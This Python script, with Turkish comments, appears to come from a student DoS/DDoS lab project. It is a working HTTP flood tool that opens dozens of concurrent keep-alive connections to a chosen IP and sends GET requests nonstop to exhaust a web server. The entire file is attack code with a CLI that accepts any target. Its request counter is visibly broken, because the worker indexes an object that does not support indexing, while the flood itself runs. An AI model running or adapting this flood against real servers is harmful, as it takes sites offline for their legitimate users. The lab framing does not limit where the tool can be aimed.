#!/usr/bin/env python3
"""DoS/DDoS projesi - HTTP flood yükü (Kişi 1)

Bir saldırgan cihazın içinde çalışır: web sunucusuna çok sayıda bağlantıyı aynı
anda açıp durmadan sayfa isteği gönderir. hping3 gibi tek paket değil, gerçek
HTTP isteğidir; web sunucusunu ve paylaşılan dar bağlantıyı meşgul eder, böylece
normal kullanıcının sayfası yavaşlar. Bir ziyaretten farkı: tek kullanıcı birkaç
istek atıp bekler, flood ise onlarca bağlantıyı hiç durmadan sürer.

Tek başına denemek için (saldırgan cihazda):
  python3 http_yuku.py 10.0.10.10 --sure 10 --baglanti 50

Asıl kullanım http_deney.py içindendir; o, 1 veya 4 saldırgandan toplam eşzamanlı
bağlantıyı eşit bölerek çağırır. demo.py de http_yuku slotundan bunu çağırabilir.
"""
import argparse
import socket
import sys
import threading
import time

ALAN = "proje.test"


def _bogucu(hedef_ip, yol, istek, bitis, sayac, dur):
    """Tek bir bağlantı hattı: bitene kadar ardı ardına istek gönderir."""
    n = 0
    while time.time() < bitis and not dur.is_set():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect((hedef_ip, 80))
            while time.time() < bitis and not dur.is_set():
                s.sendall(istek)
                veri = s.recv(4096)          # sunucuyu cevaplamaya zorla
                n += 1
                if not veri:
                    break
        except OSError:
            pass                              # reddedilen/zaman aşan bağlantı: saldırının kendisi
        finally:
            try:
                s.close()
            except OSError:
                pass
    sayac[0] += n


def flood(hedef_ip, saniye, baglanti=50, yol="/", sunucu_adi="web"):
    """saniye boyunca 'baglanti' kadar eşzamanlı hattan HTTP GET yağdırır.

    Keep-alive kullanır: her hat bağlantıyı açık tutup üst üste ister; böylece
    az sayıda cihazdan yüksek istek hızına çıkılır. Gönderilen istek sayısını döndürür.
    """
    istek = (f"GET {yol} HTTP/1.1\r\nHost: {sunucu_adi}.{ALAN}\r\n"
             f"User-Agent: flood\r\n\r\n").encode()
    bitis = time.time() + saniye
    dur = threading.Event()
    sayac = [0]
    kilit = threading.Lock()

    class Sayac:
        def __init__(self): self.n = 0
        def __iadd__(self, k):
            with kilit:
                self.n += k
            return self
    ortak = Sayac()
    isler = [threading.Thread(target=_bogucu, args=(hedef_ip, yol, istek, bitis, ortak, dur))
             for _ in range(baglanti)]
    for i in isler:
        i.start()
    try:
        for i in isler:
            i.join()
    except KeyboardInterrupt:
        dur.set()
    return ortak.n


def main():
    p = argparse.ArgumentParser(description="HTTP flood yükü (tek saldırgan)")
    p.add_argument("hedef", help="web sunucusunun IP'si, örn. 10.0.10.10")
    p.add_argument("--sure", type=float, default=10, help="saniye")
    p.add_argument("--baglanti", type=int, default=50, help="eşzamanlı bağlantı sayısı")
    a = p.parse_args()
    n = flood(a.hedef, a.sure, a.baglanti)
    print(f"{n} istek gönderildi")


if __name__ == "__main__":
    main()
